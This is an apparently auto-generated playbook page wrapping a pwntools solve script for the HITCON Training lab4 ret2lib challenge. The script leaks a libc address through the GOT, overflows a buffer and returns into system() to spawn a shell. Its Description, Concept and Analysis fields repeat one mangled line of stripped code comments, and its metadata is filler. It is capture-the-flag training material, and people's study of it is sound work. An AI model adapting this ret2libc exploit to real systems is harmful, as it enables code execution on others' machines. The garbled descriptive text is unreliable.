# lab4

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CA0AC6740B013623`
> Repository: bash-c/HITCON-Training-Writeup
> Original path: LAB/lab4/solve.py
> Source: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab4/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- oneGadget = libcBase + 0x3a9fc payload = flat(cyclic(60), oneGadget)

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- oneGadget = libcBase + 0x3a9fc payload = flat(cyclic(60), oneGadget)

## Objective

Use the documented lab4 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- lab4
- miscellaneous
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- oneGadget = libcBase + 0x3a9fc payload = flat(cyclic(60), oneGadget)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: lab4

Run the documented lab4 script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
__Auther__ = 'M4x'

from pwn import *

io = process("./ret2lib")
elf = ELF("./ret2lib")
libc = ELF("/lib/i386-linux-gnu/libc.so.6")

io.sendlineafter(" :", str(elf.got["puts"]))
io.recvuntil(" : ")
libcBase = int(io.recvuntil("\n", drop = True), 16) - libc.symbols["puts"]

success("libcBase -> {:#x}".format(libcBase))
#  oneGadget = libcBase + 0x3a9fc

#  payload = flat(cyclic(60), oneGadget)
payload = flat(cyclic(60), libcBase + libc.symbols["system"], 0xdeadbeef, next(elf.search("sh\x00")))
io.sendlineafter(" :", payload)

io.interactive()
io.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bash-c/HITCON-Training-Writeup`
- Path: `LAB/lab4/solve.py`
- Commit: `8a3e329d2f8a5ad1e0947a80bdde90d79e71d873`
- URL: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab4/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
